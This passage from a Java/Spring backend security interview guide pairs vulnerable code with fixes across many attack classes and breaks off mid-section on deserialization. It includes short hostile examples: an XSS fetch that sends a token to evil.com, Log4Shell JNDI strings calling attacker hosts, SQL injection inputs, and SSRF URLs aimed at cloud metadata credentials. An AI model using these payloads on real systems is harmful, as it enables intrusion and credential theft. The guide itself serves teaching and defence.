// spring.cloud.vault.token=${VAULT_TOKEN}
// spring.datasource.password=${vault.database.password}  // fetched at runtime
```

**Pre-commit hooks to prevent leaks:**

```bash
# .pre-commit-config.yaml
repos:
  - repo: https://github.com/Yelp/detect-secrets
    hooks:
      - id: detect-secrets
```

---

### Q19. SQL Injection Prevention — In Depth

**Answer:**

```java
// ❌ VULNERABLE — concatenation
String query = "SELECT * FROM users WHERE id = " + userId;
// Input: userId = "1; DROP TABLE users; --"

// ✅ PreparedStatement — parameterized
PreparedStatement ps = conn.prepareStatement("SELECT * FROM users WHERE id = ?");
ps.setInt(1, userId);

// ✅ JPA — parameterized JPQL
@Query("SELECT u FROM User u WHERE u.email = :email")
User findByEmail(@Param("email") String email);

// ✅ Spring Data — method name queries (no SQL at all)
User findByEmailAndStatus(String email, Status status);

// ❌ VULNERABLE even with JPA — native query concatenation
@Query(value = "SELECT * FROM users WHERE name = '" + name + "'", nativeQuery = true) // WRONG
```

**ORM safety note:** JPA/Hibernate is safe **when using parameterized queries**. Using `entityManager.createNativeQuery()` with string concatenation is just as vulnerable as raw JDBC.

| Method | Safe? |
|--------|-------|
| `PreparedStatement` with `?` | ✅ Yes |
| JPA `@Query` with `:param` | ✅ Yes |
| Spring Data method names | ✅ Yes |
| `Criteria` API | ✅ Yes |
| String concatenation in any form | ❌ No |

---

### Q20. Password Storage Best Practices — Hash + Salt + Pepper

**Answer:**

| Layer | What it is | Purpose |
|-------|-----------|---------|
| **Hash** | One-way function (BCrypt/Argon2) | Can't reverse to get password |
| **Salt** | Random value per password (stored with hash) | Prevents rainbow table attacks |
| **Pepper** | Secret value, same for all passwords (stored in Vault, NOT in DB) | Even if DB is stolen, hashes can't be cracked without pepper |

```java
// Spring Security configuration
@Bean
public PasswordEncoder passwordEncoder() {
    return new BCryptPasswordEncoder(12);
}

// Registration
public User register(String username, String rawPassword) {
    User user = new User();
    user.setUsername(username);
    user.setPassword(passwordEncoder.encode(rawPassword));
    // BCrypt automatically generates and embeds a unique salt
    return userRepository.save(user);
}

// Login verification
public boolean authenticate(String username, String rawPassword) {
    User user = userRepository.findByUsername(username)
        .orElseThrow(() -> new BadCredentialsException("Invalid credentials"));
    return passwordEncoder.matches(rawPassword, user.getPassword());
    // BCrypt extracts the salt from the stored hash and re-hashes
}
```

**Argon2 (newer, recommended by OWASP):**

```java
@Bean
public PasswordEncoder passwordEncoder() {
    return new Argon2PasswordEncoder(
        16,   // salt length
        32,   // hash length
        1,    // parallelism
        65536, // memory in KB (64MB)
        3     // iterations
    );
}
```

---

### Q21. API Key vs OAuth Token vs JWT — When to Use Each?

**Answer:**

| Mechanism | What it is | Use case | Revocable? |
|-----------|-----------|----------|------------|
| **API Key** | Static string identifying a client | Machine-to-machine, public APIs (Google Maps) | Yes, but requires key rotation |
| **OAuth Token** | Dynamically issued, scoped access token | User-authorized access to resources | Yes (token store) |
| **JWT** | Self-contained signed token with claims | Stateless auth in microservices | Not easily (must wait for expiry or use blacklist) |

```
API Key:    "Who is calling?" (identification)
OAuth:      "What are they allowed to do?" (delegated authorization)
JWT:        "Who is this, and what can they do?" (authentication + claims)
```

| Scenario | Best choice |
|----------|-------------|
| Third-party developers using your API | API Key (+ OAuth for user data) |
| User login to your web app | OAuth 2.0 + JWT |
| Microservice A calls Microservice B | JWT (service-to-service) or mTLS |
| Mobile app accessing user data | OAuth 2.0 Authorization Code + PKCE |
| Webhook callbacks | API Key (+ HMAC signature verification) |

**Follow-up trap:** *"Can you use JWT as an API Key?"*
→ Technically yes, but it's a misuse. JWTs contain claims and have expiry — they're designed for short-lived auth. API keys are long-lived identifiers. Using JWT as an API key means either it expires too quickly (bad UX) or doesn't expire (security risk).

---

### Q22. Session Fixation Attack and Prevention

**Answer:**

**Attack flow:**
1. Attacker visits site, gets session ID: `JSESSIONID=abc123`
2. Attacker tricks victim into using that session: `https://site.com/login?JSESSIONID=abc123`
3. Victim logs in — session `abc123` is now authenticated
4. Attacker uses `abc123` — now has victim's authenticated session

**Prevention:**

```java
// Spring Security does this automatically, but here's the concept:
@Override
protected void configure(HttpSecurity http) throws Exception {
    http.sessionManagement()
        .sessionFixation().migrateSession()  // default — creates new session on login
        // .sessionFixation().newSession()   // stricter — new session, no attribute migration
        // .sessionFixation().none()         // ❌ DANGEROUS — keeps same session ID
}
```

The key defense: **always regenerate the session ID after authentication**. `migrateSession()` creates a new session and copies attributes from the old one. The old session ID becomes invalid.

---

### Q23. Clickjacking — X-Frame-Options and Content-Security-Policy

**Answer:**

**Clickjacking attack:** Attacker embeds your site in a transparent `<iframe>` on their page. User thinks they're clicking on the attacker's page but actually clicks on your hidden page (e.g., "Delete Account" button).

**Prevention headers:**

```java
// Spring Security — configured by default
@Override
protected void configure(HttpSecurity http) throws Exception {
    http.headers()
        .frameOptions().deny()              // X-Frame-Options: DENY
        .contentSecurityPolicy("frame-ancestors 'none'"); // CSP: frame-ancestors 'none'
}
```

| Header | Value | Effect |
|--------|-------|--------|
| `X-Frame-Options: DENY` | No framing allowed | Prevents all iframe embedding |
| `X-Frame-Options: SAMEORIGIN` | Only same origin can frame | Allows your own site to frame |
| `Content-Security-Policy: frame-ancestors 'none'` | Modern replacement | More flexible, overrides X-Frame-Options |

---

### Q24. Security Headers Every API Should Set

**Answer:**

```java
@Override
protected void configure(HttpSecurity http) throws Exception {
    http.headers()
        // Prevent MIME type sniffing
        .contentTypeOptions()     // X-Content-Type-Options: nosniff
        .and()
        // Force HTTPS for 1 year (including subdomains)
        .httpStrictTransportSecurity()
            .includeSubDomains(true)
            .maxAgeInSeconds(31536000)  // Strict-Transport-Security
        .and()
        // Prevent clickjacking
        .frameOptions().deny()
        .and()
        // XSS protection (legacy, CSP is better)
        .xssProtection().block()
        .and()
        // Content Security Policy
        .contentSecurityPolicy("default-src 'self'; script-src 'self'; object-src 'none'");
}
```

| Header | Purpose | Value |
|--------|---------|-------|
| `X-Content-Type-Options` | Prevent MIME sniffing | `nosniff` |
| `Strict-Transport-Security` | Force HTTPS | `max-age=31536000; includeSubDomains` |
| `X-Frame-Options` | Prevent clickjacking | `DENY` |
| `Content-Security-Policy` | Control resource loading | `default-src 'self'` |
| `Cache-Control` | Prevent caching sensitive data | `no-store, no-cache` |
| `X-XSS-Protection` | Legacy XSS protection | `1; mode=block` |
| `Referrer-Policy` | Control referrer leakage | `strict-origin-when-cross-origin` |

---

### Q25. Principle of Least Privilege in Backend Design

**Answer:**

**Definition:** Every component should have the **minimum permissions** necessary to perform its function — nothing more.

**Applications in backend:**

| Layer | Least Privilege Applied |
|-------|------------------------|
| **Database** | App DB user has only SELECT/INSERT on needed tables, not DBA access |
| **API endpoints** | Role-based access — `@PreAuthorize("hasRole('ADMIN')")` |
| **Microservices** | Each service has its own DB credentials, scoped to its data |
| **Cloud IAM** | Lambda/container has only the specific S3 bucket + DynamoDB table it needs |
| **File system** | App runs as non-root, read-only filesystem where possible |
| **Network** | Service can only call the services it needs (network policies) |

```java
// Spring Security — method-level authorization
@Service
public class UserService {

    @PreAuthorize("hasRole('ADMIN')")
    public void deleteUser(Long userId) { /* ... */ }

    @PreAuthorize("#userId == authentication.principal.id")
    public UserProfile getProfile(Long userId) { /* ... */ }

    @PreAuthorize("hasAnyRole('ADMIN', 'MANAGER') and #department == authentication.principal.department")
    public List<User> getDepartmentUsers(String department) { /* ... */ }
}
```

**Follow-up trap:** *"Your microservice needs to call 3 other services. Should it use a single super-admin token?"*
→ No. Each call should use scoped credentials. Service A's token to call Service B should only grant the specific operations it needs on B. If Service A is compromised, damage is limited.

---

## Part 2: Scenario-Based Q&A

### Scenario 1: "Your API stores passwords as MD5. What's wrong? Fix it."

**Answer:**

**What's wrong:**
- MD5 produces a **fixed 128-bit hash** — too short, collision-prone
- MD5 is **blazingly fast** (~40 billion hashes/sec on GPU) — attacker can brute-force all 8-char passwords in minutes
- No salt → rainbow table attack recovers passwords instantly
- MD5 has known **collision vulnerabilities** since 2004

**Migration strategy (zero-downtime):**

```java
@Service
public class PasswordMigrationService {
    private final PasswordEncoder bcrypt = new BCryptPasswordEncoder(12);

    public boolean authenticate(String username, String rawPassword) {
        User user = userRepository.findByUsername(username)
            .orElseThrow(() -> new BadCredentialsException("Invalid credentials"));

        if (user.getPasswordFormat() == PasswordFormat.MD5) {
            // Verify against old MD5 hash
            String md5Hash = DigestUtils.md5Hex(rawPassword);
            if (!md5Hash.equals(user.getPassword())) {
                throw new BadCredentialsException("Invalid credentials");
            }
            // Re-hash with BCrypt and update
            user.setPassword(bcrypt.encode(rawPassword));
            user.setPasswordFormat(PasswordFormat.BCRYPT);
            userRepository.save(user);
            return true;
        }

        // Already BCrypt
        return bcrypt.matches(rawPassword, user.getPassword());
    }
}
```

**Migration plan:**
1. Add `password_format` column (default `MD5`)
2. On each successful login, re-hash with BCrypt, update format to `BCRYPT`
3. After 90 days, force password reset for remaining MD5 users
4. Eventually remove MD5 support entirely

---

### Scenario 2: "Penetration test found SQL injection in login. Show vulnerable vs fixed code."

**Answer:**

```java
// ❌ VULNERABLE CODE — found by pen test
public User login(String username, String password) {
    String sql = "SELECT * FROM users WHERE username = '" + username
               + "' AND password = '" + password + "'";
    // Attacker input: username = "admin' --"
    // Resulting SQL: SELECT * FROM users WHERE username = 'admin' --' AND password = ''
    // The -- comments out the password check → logs in as admin
    return jdbcTemplate.queryForObject(sql, new UserRowMapper());
}

// ✅ FIXED CODE — parameterized query
public User login(String username, String password) {
    String sql = "SELECT * FROM users WHERE username = ? AND password_hash = ?";
    String hashedPassword = passwordEncoder.encode(password); // Should use BCrypt match, not this
    return jdbcTemplate.queryForObject(sql, new UserRowMapper(), username, hashedPassword);
}

// ✅✅ PROPERLY FIXED — don't check password in SQL at all
public User login(String username, String rawPassword) {
    User user = userRepository.findByUsername(username)
        .orElseThrow(() -> new BadCredentialsException("Invalid credentials"));

    if (!passwordEncoder.matches(rawPassword, user.getPasswordHash())) {
        throw new BadCredentialsException("Invalid credentials");
    }
    return user;
}
```

> **Key insight:** The proper fix isn't just parameterization — it's also separating user lookup from password verification. Fetch the user, then verify the hash in Java code.

---

### Scenario 3: "JWT has no expiry set. What attacks are possible?"

**Answer:**

If a JWT has no `exp` claim, it's valid **forever**:

| Attack | How |
|--------|-----|
| **Token theft** | Stolen token via XSS, log files, network sniffing → permanent access |
| **Replay attack** | Captured token replayed indefinitely |
| **Privilege persistence** | User fired, role revoked, but old token still works |
| **No forced rotation** | Can't force users to re-authenticate |

**Fix:**

```java
// Always set expiry
String jwt = Jwts.builder()
    .setSubject(userId)
    .setIssuedAt(new Date())
    .setExpiration(new Date(System.currentTimeMillis() + 15 * 60 * 1000)) // 15 minutes
    .signWith(key)
    .compact();

// Validate expiry on every request
try {
    Claims claims = Jwts.parserBuilder()
        .setSigningKey(key)
        .build()
        .parseClaimsJws(token)
        .getBody();
    // jjwt automatically rejects expired tokens
} catch (ExpiredJwtException e) {
    throw new AuthException("Token expired");
}
```

**Follow-up trap:** *"What if someone steals a token that's valid for 15 minutes?"*
→ 15 minutes of damage vs forever. You can also maintain a token blacklist (in Redis) for immediate revocation of compromised tokens, checked on every request.

---

### Scenario 4: "User can access another user's data by changing the URL ID."

**Answer:**

This is **IDOR (Insecure Direct Object Reference)**:

```
GET /api/orders/1001  → returns user A's order ✅
GET /api/orders/1002  → returns user B's order 😱 (no ownership check!)
```

```java
// ❌ VULNERABLE
@GetMapping("/api/orders/{id}")
public Order getOrder(@PathVariable Long id) {
    return orderRepository.findById(id).orElseThrow();
}

// ✅ FIXED — ownership check
@GetMapping("/api/orders/{id}")
public Order getOrder(@PathVariable Long id, @AuthenticationPrincipal UserDetails user) {
    Order order = orderRepository.findById(id)
        .orElseThrow(() -> new ResourceNotFoundException("Order not found"));
    if (!order.getUserId().equals(user.getId())) {
        throw new AccessDeniedException("Access denied");
    }
    return order;
}

// ✅✅ BEST — query scoped to user (IDOR impossible)
@GetMapping("/api/orders/{id}")
public Order getOrder(@PathVariable Long id, @AuthenticationPrincipal UserDetails user) {
    return orderRepository.findByIdAndUserId(id, user.getId())
        .orElseThrow(() -> new ResourceNotFoundException("Order not found"));
    // If the order doesn't belong to this user, it simply "doesn't exist"
}
```

**Additional defenses:**
- Use UUIDs instead of sequential IDs (harder to guess, but NOT a security measure alone)
- Centralized authorization checks via Spring Security `@PostAuthorize`

---

### Scenario 5: "Microservices communicate over plain HTTP internally."

**Answer:**

**Risk:** Anyone on the internal network can sniff traffic, perform MITM attacks, inject requests. "Internal" doesn't mean "safe" — lateral movement after a breach is common.

**Solutions (from simplest to most robust):**

| Approach | Complexity | Security |
|----------|-----------|----------|
| TLS between services | Low | Good |
| **mTLS (mutual TLS)** | Medium | Great |
| Service mesh (Istio/Linkerd) | High | Best |

**mTLS — both sides verify each other:**

```yaml
# Spring Boot application.yml for mTLS
server:
  ssl:
    enabled: true
    key-store: classpath:service-a-keystore.p12
    key-store-password: ${KEYSTORE_PASSWORD}
    trust-store: classpath:truststore.p12
    trust-store-password: ${TRUSTSTORE_PASSWORD}
    client-auth: need  # Require client certificate
```

**Service mesh approach (Istio):**
- Istio sidecar proxies handle mTLS automatically
- No code changes needed
- Automatic certificate rotation
- Policy enforcement (which service can call which)

---

### Scenario 6: "Your API returns stack traces in error responses to clients."

**Answer:**

**Risk — Information Disclosure:**
- Stack traces reveal: framework versions, library names, internal class names, file paths, SQL query structure
- An attacker uses this to identify vulnerable components and craft targeted attacks

```java
// ❌ What the client sees:
{
  "error": "java.sql.SQLException: ORA-00942: table or column does not exist",
  "trace": "at com.myapp.dao.UserDao.findByEmail(UserDao.java:45)\n
            at com.myapp.service.AuthService.login(AuthService.java:28)\n
            at org.hibernate.internal.SessionImpl..."
}

// ✅ Global exception handler
@RestControllerAdvice
public class GlobalExceptionHandler {

    private static final Logger log = LoggerFactory.getLogger(GlobalExceptionHandler.class);

    @ExceptionHandler(Exception.class)
    public ResponseEntity<ErrorResponse> handleAll(Exception ex, HttpServletRequest req) {
        String traceId = UUID.randomUUID().toString();
        log.error("Unhandled exception [traceId={}]: {}", traceId, ex.getMessage(), ex);

        return ResponseEntity.status(500).body(new ErrorResponse(
            "An internal error occurred. Reference: " + traceId,
            500
        ));
    }

    @ExceptionHandler(ResourceNotFoundException.class)
    public ResponseEntity<ErrorResponse> handleNotFound(ResourceNotFoundException ex) {
        return ResponseEntity.status(404).body(new ErrorResponse(ex.getMessage(), 404));
    }
}
```

**Key rule:** Log the full stack trace server-side (for debugging). Return a **generic error message + trace ID** to the client.

---

### Scenario 7: "Redis stores session data without encryption."

**Answer:**

**Risk:** If Redis is compromised (no auth, exposed port, or network breach), attacker gets all active sessions — user IDs, roles, tokens.

**Mitigations:**

```java
// 1. Enable Redis AUTH
// spring.redis.password=${REDIS_PASSWORD}

// 2. Enable TLS for Redis connections
@Bean
public LettuceConnectionFactory redisConnectionFactory() {
    RedisStandaloneConfiguration config = new RedisStandaloneConfiguration();
    config.setHostName("redis.internal");
    config.setPort(6380); // TLS port
    config.setPassword(RedisPassword.of(redisPassword));

    LettuceClientConfiguration clientConfig = LettuceClientConfiguration.builder()
        .useSsl()
        .build();

    return new LettuceConnectionFactory(config, clientConfig);
}

// 3. Encrypt sensitive session attributes before storing
// 4. Redis should not be exposed to the internet (bind 127.0.0.1 or use VPC)
// 5. Enable Redis ACLs (Redis 6+) — restrict commands per user
```

**Data-at-rest encryption:** Use Redis Enterprise with encryption, or encrypt at the application level before storing.

---

### Scenario 8: "A developer committed AWS keys to Git."

**Answer:**

**Immediate action (assume the keys are already compromised):**

1. **Rotate the AWS keys immediately** — create new keys, delete old ones
2. **Check CloudTrail** — audit what the leaked keys were used for
3. **Revoke any resources** created by the compromised keys
4. **Remove from Git history** (not just delete the file):

```bash
# Remove sensitive file from entire Git history
git filter-branch --force --index-filter \
  'git rm --cached --ignore-unmatch path/to/credentials.properties' \
  --prune-empty --tag-name-filter cat -- --all
git push --force --all
```

**Prevention:**

```bash
# 1. .gitignore
*.env
credentials.properties
application-local.properties

# 2. Pre-commit hooks (detect-secrets, git-secrets)
git secrets --install
git secrets --register-aws

# 3. Use Vault / AWS Secrets Manager / environment variables
# 4. CI/CD: scan for secrets in PRs (GitHub secret scanning, TruffleHog)
```

> **Critical:** Even after force-pushing, anyone who has cloned the repo still has the old commits. Treat the keys as permanently compromised. Always rotate first, clean up second.

---

### Scenario 9: "Your CORS config allows all origins (*) in production."

**Answer:**

```java
// ❌ VULNERABLE
.allowedOrigins("*")            // Any website can call your API
.allowCredentials(true)         // Browsers actually REJECT this combination

// ✅ FIXED
.allowedOrigins("https://app.mycompany.com", "https://admin.mycompany.com")
.allowCredentials(true)
```

**Risks of `Access-Control-Allow-Origin: *`:**
- Any malicious website can make API calls on behalf of your logged-in users
- Combined with user's cookies → full account takeover
- Attackers can read responses (unlike CSRF which only sends requests)

**For APIs consumed by many clients (public API):**
```java
// Validate origin dynamically
@Override
public void addCorsMappings(CorsRegistry registry) {
    registry.addMapping("/public-api/**")
        .allowedOriginPatterns("https://*.trusted-partner.com")
        .allowedMethods("GET")           // Read-only for public
        .allowCredentials(false);        // No cookies needed
}
```

---

### Scenario 10: "API has no rate limiting. Under DDoS attack."

**Answer:**

**Immediate response:**
1. Enable cloud provider's DDoS protection (AWS Shield, Cloudflare)
2. Block attacking IPs at WAF/load balancer level
3. Deploy rate limiting immediately

**Implementation:**

```java
// Using Bucket4j with Spring Boot
@Bean
public FilterRegistrationBean<RateLimitFilter> rateLimitFilter() {
    Bandwidth limit = Bandwidth.classic(100, Refill.greedy(100, Duration.ofMinutes(1)));
    // 100 requests per minute per IP

    FilterRegistrationBean<RateLimitFilter> registration = new FilterRegistrationBean<>();
    registration.setFilter(new RateLimitFilter(limit));
    registration.addUrlPatterns("/api/*");
    return registration;
}

// Tiered rate limiting
Map<String, Bandwidth> tiers = Map.of(
    "/api/login",    Bandwidth.classic(5, Refill.greedy(5, Duration.ofMinutes(1))),   // Strict
    "/api/search",   Bandwidth.classic(30, Refill.greedy(30, Duration.ofMinutes(1))), // Moderate
    "/api/read",     Bandwidth.classic(200, Refill.greedy(200, Duration.ofMinutes(1))) // Lenient
);
```

**Response headers for rate limiting:**
```
HTTP/1.1 429 Too Many Requests
Retry-After: 30
X-RateLimit-Limit: 100
X-RateLimit-Remaining: 0
X-RateLimit-Reset: 1709245600
```

---

### Scenario 11: "Password reset link works indefinitely."

**Answer:**

**Risks:**
- Old reset emails in compromised inboxes → account takeover months later
- Shared/forwarded emails expose permanent reset links
- No way to invalidate leaked links

**Fix:**

```java
@Service
public class PasswordResetService {

    public String createResetToken(String email) {
        User user = userRepository.findByEmail(email)
            .orElseReturn(null); // Don't reveal if email exists

        if (user == null) return "If the email exists, a reset link has been sent.";

        String token = UUID.randomUUID().toString();
        PasswordResetToken resetToken = new PasswordResetToken();
        resetToken.setToken(hashToken(token)); // Store hash, not raw token
        resetToken.setUserId(user.getId());
        resetToken.setExpiresAt(Instant.now().plus(1, ChronoUnit.HOURS)); // 1-hour expiry
        resetToken.setUsed(false);
        resetTokenRepository.save(resetToken);

        emailService.sendResetLink(email, token); // Send raw token in email
        return "If the email exists, a reset link has been sent.";
    }

    public void resetPassword(String token, String newPassword) {
        PasswordResetToken stored = resetTokenRepository
            .findByToken(hashToken(token))
            .orElseThrow(() -> new BadRequestException("Invalid token"));

        if (stored.isUsed()) throw new BadRequestException("Token already used");
        if (stored.getExpiresAt().isBefore(Instant.now()))
            throw new BadRequestException("Token expired");

        User user = userRepository.findById(stored.getUserId()).orElseThrow();
        user.setPassword(passwordEncoder.encode(newPassword));
        userRepository.save(user);

        stored.setUsed(true); // Mark as used — one-time only
        resetTokenRepository.save(stored);
    }
}
```

**Best practices:**
- Token expires in **1 hour max**
- **One-time use** — mark as used after consumption
- Hash the token in DB (if someone steals the DB, they can't use raw tokens)
- **Invalidate all existing tokens** when a new reset is requested

---

### Scenario 12: "Your Spring Security config allows all endpoints by default."

**Answer:**

```java
// ❌ VULNERABLE — default allow
@Override
protected void configure(HttpSecurity http) throws Exception {
    http.authorizeRequests()
        .antMatchers("/admin/**").hasRole("ADMIN")
        // Everything else — no rule → allowed by default!
        .and().formLogin();
}

// ✅ FIXED — whitelist approach (deny by default)
@Override
protected void configure(HttpSecurity http) throws Exception {
    http.authorizeRequests()
        .antMatchers("/public/**", "/health", "/login").permitAll()
        .antMatchers("/admin/**").hasRole("ADMIN")
        .antMatchers("/api/**").authenticated()
        .anyRequest().denyAll()  // ← CRITICAL: deny everything not explicitly permitted
        .and()
        .formLogin();
}
```

**Rule:** Security must be **deny-by-default**. New endpoints should be inaccessible until explicitly granted access. If a developer forgets to add a rule, the endpoint is blocked (safe) rather than open (vulnerable).

---

### Scenario 13: "JWT stored in LocalStorage. Security concern?"

**Answer:**

| Storage | XSS Vulnerable? | CSRF Vulnerable? |
|---------|-----------------|------------------|
| `localStorage` | ✅ **Yes** — JS can read it | ❌ No — not sent automatically |
| `HttpOnly Secure Cookie` | ❌ **No** — JS cannot access | ✅ Yes (mitigated with SameSite) |

```javascript
// ❌ localStorage — any XSS script steals the token
localStorage.setItem("token", jwt);
// Attacker's XSS payload: fetch('https://evil.com/steal?t=' + localStorage.getItem('token'))

// ✅ HttpOnly Secure SameSite cookie — set by server
// Set-Cookie: token=eyJ...; HttpOnly; Secure; SameSite=Strict; Path=/; Max-Age=900
```

```java
// Server-side: set JWT in HttpOnly cookie
ResponseCookie cookie = ResponseCookie.from("token", jwt)
    .httpOnly(true)        // JS cannot access
    .secure(true)          // HTTPS only
    .sameSite("Strict")    // Prevents CSRF
    .path("/")
    .maxAge(Duration.ofMinutes(15))
    .build();
response.addHeader(HttpHeaders.SET_COOKIE, cookie.toString());
```

**Follow-up trap:** *"If the cookie is HttpOnly, how does the frontend know if the user is logged in?"*
→ Use a separate non-HttpOnly cookie or response header with non-sensitive info (e.g., `isLoggedIn=true`, `username=john`). Or create a `/api/me` endpoint that the frontend calls on load.

---

### Scenario 14: "Logs contain full credit card numbers."

**Answer:**

**Violations:** PCI-DSS, GDPR, and basic security hygiene. Logs are often stored in plaintext, shared with monitoring tools, and accessed by many engineers.

```java
// ❌ NEVER LOG PII
log.info("Processing payment for card: {}", request.getCardNumber());
// Output: "Processing payment for card: 4111111111111111"

// ✅ Mask sensitive data
public class PiiMasker {
    public static String maskCardNumber(String cardNumber) {
        if (cardNumber == null || cardNumber.length() < 4) return "****";
        return "**** **** **** " + cardNumber.substring(cardNumber.length() - 4);
    }

    public static String maskEmail(String email) {
        int atIndex = email.indexOf('@');
        if (atIndex <= 1) return "***@" + email.substring(atIndex + 1);
        return email.charAt(0) + "***" + email.substring(atIndex);
    }
}

log.info("Processing payment for card: {}", PiiMasker.maskCardNumber(cardNumber));
// Output: "Processing payment for card: **** **** **** 1111"
```

**Logback pattern masking:**

```xml
<!-- logback.xml — regex-based masking -->
<appender name="STDOUT" class="ch.qos.logback.core.ConsoleAppender">
    <encoder class="ch.qos.logback.core.encoder.LayoutWrappingEncoder">
        <layout class="com.myapp.MaskingPatternLayout">
            <pattern>%d %-5level %logger - %msg%n</pattern>
            <maskPattern>\b\d{13,16}\b</maskPattern>  <!-- Card numbers -->
            <maskPattern>\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b</maskPattern>
        </layout>
    </encoder>
</appender>
```

**Data minimization principle:** Don't log what you don't need. Do you really need the card number in the log? Log the transaction ID instead.

---

### Scenario 15: "Your app uses an ancient version of Log4j."

**Answer:**

**CVE-2021-44228 (Log4Shell)** — one of the most critical vulnerabilities in history:

- **Severity:** CVSS 10.0 (maximum)
- **Impact:** Remote Code Execution (RCE) — attacker runs arbitrary code on your server
- **Affected:** Log4j 2.0-beta9 through 2.14.1
- **Attack:** `${jndi:ldap://attacker.com/exploit}` in any logged string

```
User-Agent: ${jndi:ldap://evil.com/exploit}
     ↓ (server logs the User-Agent header)
Log4j evaluates the JNDI lookup
     ↓
Connects to evil.com LDAP server
     ↓
Downloads and executes malicious Java class
     ↓
Full RCE — game over
```

**Fix:**

```xml
<!-- Update to patched version immediately -->
<dependency>
    <groupId>org.apache.logging.log4j</groupId>
    <artifactId>log4j-core</artifactId>
    <version>2.21.1</version> <!-- Use latest -->
</dependency>
```

**Dependency scanning tools:**
- `mvn dependency:tree | grep log4j` — find log4j in dependency tree
- **OWASP Dependency-Check** — scans all dependencies for known CVEs
- **Snyk, Dependabot** — automated PR for vulnerable dependencies
- **SCA (Software Composition Analysis)** in CI/CD pipeline

---

### Scenario 16: "File upload endpoint accepts any file type including .jsp."

**Answer:**

**Risk:** Attacker uploads a `.jsp` file → server executes it → Remote Code Execution.

```java
// ❌ VULNERABLE — no validation
@PostMapping("/upload")
public String upload(@RequestParam("file") MultipartFile file) {
    Path dest = Paths.get("/uploads/" + file.getOriginalFilename());
    file.transferTo(dest);
    return "Uploaded";
}

// ✅ FIXED — comprehensive validation
@PostMapping("/upload")
public String upload(@RequestParam("file") MultipartFile file) {
    // 1. Whitelist allowed extensions
    String filename = file.getOriginalFilename();
    Set<String> allowedExtensions = Set.of("jpg", "jpeg", "png", "pdf");
    String extension = FilenameUtils.getExtension(filename).toLowerCase();
    if (!allowedExtensions.contains(extension)) {
        throw new BadRequestException("File type not allowed");
    }

    // 2. Validate content type (don't trust the extension alone)
    String contentType = file.getContentType();
    Set<String> allowedTypes = Set.of("image/jpeg", "image/png", "application/pdf");
    if (!allowedTypes.contains(contentType)) {
        throw new BadRequestException("Content type not allowed");
    }

    // 3. Check file magic bytes (content sniffing)
    byte[] header = new byte[8];
    file.getInputStream().read(header);
    // Verify JPEG starts with FF D8, PNG starts with 89 50 4E 47, etc.

    // 4. Limit file size
    if (file.getSize() > 10 * 1024 * 1024) { // 10MB
        throw new BadRequestException("File too large");
    }

    // 5. Rename file — never use original filename
    String storedName = UUID.randomUUID() + "." + extension;

    // 6. Store outside web root (not accessible via URL directly)
    Path dest = Paths.get("/secure-uploads/" + storedName);
    file.transferTo(dest);

    return "Uploaded as " + storedName;
}
```

**Additional defenses:**
- Store files in object storage (S3) rather than on the application server
- Serve uploaded files from a separate domain (prevents cookie theft)
- Scan uploaded files with antivirus/malware detection

---

### Scenario 17: "API endpoint does server-side HTTP call with user-provided URL."

**Answer:**

This is **SSRF (Server-Side Request Forgery)**:

```java
// ❌ VULNERABLE — user controls the URL
@GetMapping("/proxy")
public String proxyRequest(@RequestParam String url) {
    return restTemplate.getForObject(url, String.class);
}
// Attacker: /proxy?url=http://169.254.169.254/latest/meta-data/iam/credentials
// → Fetches AWS instance credentials from the metadata service
// Attacker: /proxy?url=http://internal-admin:8080/admin/deleteAll
// → Accesses internal services not exposed to the internet
```

```java
// ✅ FIXED — URL validation
@GetMapping("/proxy")
public String proxyRequest(@RequestParam String url) {
    URI uri = URI.create(url);

    // 1. Whitelist allowed domains
    Set<String> allowedHosts = Set.of("api.partner.com", "cdn.trusted.com");
    if (!allowedHosts.contains(uri.getHost())) {
        throw new BadRequestException("Domain not allowed");
    }

    // 2. Block private/internal IPs
    InetAddress address = InetAddress.getByName(uri.getHost());
    if (address.isSiteLocalAddress() || address.isLoopbackAddress()
        || address.isLinkLocalAddress()) {
        throw new BadRequestException("Internal addresses not allowed");
    }

    // 3. Enforce HTTPS only
    if (!"https".equals(uri.getScheme())) {
        throw new BadRequestException("HTTPS required");
    }

    return restTemplate.getForObject(uri, String.class);
}
```

> **Warning:** DNS rebinding can bypass IP checks. Resolve the hostname to IP, validate the IP, then make the request using the resolved IP. Don't resolve twice.

---

### Scenario 18: "Your BCrypt hash starts with $2a$ but recommendation is $2b$."

**Answer:**

| Version | Meaning |
|---------|---------|
| `$2a$` | Original BCrypt — has a bug in non-ASCII password handling |
| `$2b$` | Bug fix for `$2a$` (OpenBSD) — current recommendation |
| `$2y$` | PHP-specific fix (equivalent to `$2b$`) |

**Practical impact:** For ASCII-only passwords (which most are), `$2a$` and `$2b$` produce the same hash. The bug only affects passwords with characters > 127 bytes.

```java
// Spring's BCryptPasswordEncoder uses $2a$ by default
// This is fine for most applications

// If you want $2b$ explicitly:
BCryptPasswordEncoder encoder = new BCryptPasswordEncoder(
    BCryptPasswordEncoder.BCryptVersion.$2B, 12
);
```

**Should you migrate?** Only if your application handles non-ASCII passwords and you're on an old BCrypt implementation. For most applications, `$2a$` with a cost factor of 12 is perfectly secure.

---

### Scenario 19: "Admin panel accessible without authentication at /admin."

**Answer:**

This is **Security Misconfiguration** (OWASP #5):

```java
// ❌ MISCONFIGURED — /admin is open
http.authorizeRequests()
    .antMatchers("/api/**").authenticated()
    // /admin not mentioned → defaults to permitAll

// ✅ FIXED
http.authorizeRequests()
    .antMatchers("/public/**", "/health").permitAll()
    .antMatchers("/admin/**").hasRole("ADMIN")
    .antMatchers("/api/**").authenticated()
    .anyRequest().denyAll();  // Catch-all deny
```

**Checklist for security misconfiguration:**
- [ ] Default deny (`anyRequest().denyAll()`)
- [ ] Change default credentials (admin/admin)
- [ ] Remove debug endpoints (`/actuator`, `/h2-console`, `/swagger-ui`)
- [ ] Disable directory listing
- [ ] Remove sample applications from production
- [ ] Disable unnecessary HTTP methods (TRACE, OPTIONS if not needed)
- [ ] Set security headers (see Q24)

```java
// Spring Actuator — lock it down
management:
  endpoints:
    web:
      exposure:
        include: health,info  # Only expose what's needed
  endpoint:
    health:
      show-details: never     # Don't reveal internals
```

---

### Scenario 20: "Deserialization of untrusted data causes RCE."

**Answer:**

Java deserialization is one of the most dangerous vulnerability classes:

```java
// ❌ VULNERABLE — deserializing untrusted data
ObjectInputStream ois = new ObjectInputStream(request.getInputStream());
Object obj = ois.readObject(); // Attacker sends a crafted byte stream → RCE
```

**How the attack works:**
